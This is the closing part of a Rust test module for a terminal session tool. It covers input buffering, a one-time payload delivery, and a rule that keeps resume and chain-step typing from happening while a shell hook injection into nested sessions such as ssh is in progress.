        assert_eq!(e.route_input(&chunk, false, None, t0), InputRoute::Hold);
        assert_eq!(e.route_input(b"b", false, None, t0), InputRoute::FlushThenDeliver);
        let (_, held) = e.take_payload(None).expect("payload");
        assert_eq!(held.len(), HOLD_CAP, "everything held so far follows the payload");
        assert_eq!(e.take_payload(None), None, "the payload goes out once");
    }

    /// The resume-sequencing contract: `reestablish` may only type the
    /// inner-CLI resume when the nested world is hooked or hookless — never
    /// while an injection is still in flight.
    #[test]
    fn nest_state_gates_the_resume() {
        assert_eq!(NestState::Absent, NestState::Absent);
        assert_ne!(NestState::Pending, NestState::Hooked);
        assert!(reestablish::resume_may_send(NestState::Absent));
        assert!(reestablish::resume_may_send(NestState::Hooked));
        assert!(
            !reestablish::resume_may_send(NestState::Pending),
            "an in-flight injection must park the resume"
        );
        // typed-ssh-nested: the same predicate now gates the NEXT CHAIN STEP
        // too (`Phase::AwaitStepHooked`). Typed remote shells are the first
        // common multi-step chain (`ssh <host>` then `sudo su`), and typing
        // step 2 mid-injection put the reader line in the WRONG shell — the
        // innermost world hooked but labelled depth 1, the shell in between
        // left unhooked. Both edges must read the identical rule, which is
        // what sharing this function guarantees.
        for nest in [NestState::Absent, NestState::Pending, NestState::Hooked] {
            assert_eq!(
                reestablish::resume_may_send(nest),
                nest != NestState::Pending,
                "the step edge and the resume edge must agree for {nest:?}"
            );
        }
    }
}
